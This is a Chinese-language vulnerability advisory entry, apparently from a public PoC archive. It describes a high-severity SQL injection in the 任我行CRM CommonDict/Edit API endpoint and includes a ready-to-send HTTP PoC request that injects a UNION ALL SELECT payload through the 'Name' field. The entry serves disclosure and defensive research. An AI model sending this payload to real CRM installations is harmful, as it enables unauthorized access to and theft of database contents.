---
title: 任我行CRM /CommonDict/Edit SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 任我行CRM
published: '2024-11-14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/f4290217-a120-473e-b85b-8d5a6063921e
biupoc_url: https://poc.biu.life/ti/3XIjLIYIka4JlTZritDdiAlPwXKoUOkRWa1FhvZ9h4vQcnOhG9Waj1HL0kLpdl6TUPElWI4i8O4R8MFUe8HH7AYsdLU-RQQm
references: []
---

# 任我行CRM /CommonDict/Edit SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3XIjLIYIka4JlTZritDdiAlPwXKoUOkRWa1FhvZ9h4vQcnOhG9Waj1HL0kLpdl6TUPElWI4i8O4R8MFUe8HH7AYsdLU-RQQm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：任我行CRM
- **收录日期**：2024-11-14
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /crm/api/OpenApi/CommonDict/Edit?accesstoken=1&accesskey=1&timestamp=1&nonce=1&signature=1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

enumType=69&data={"ID":"1","Name":"'+UNION+ALL+SELECT+@@VERSION--"}
```

独立文件：[`pocs/2024/2024_任我行crm-commondict-edit-sql注入漏洞.http`](../../pocs/2024/2024_任我行crm-commondict-edit-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/f4290217-a120-473e-b85b-8d5a6063921e
- 无
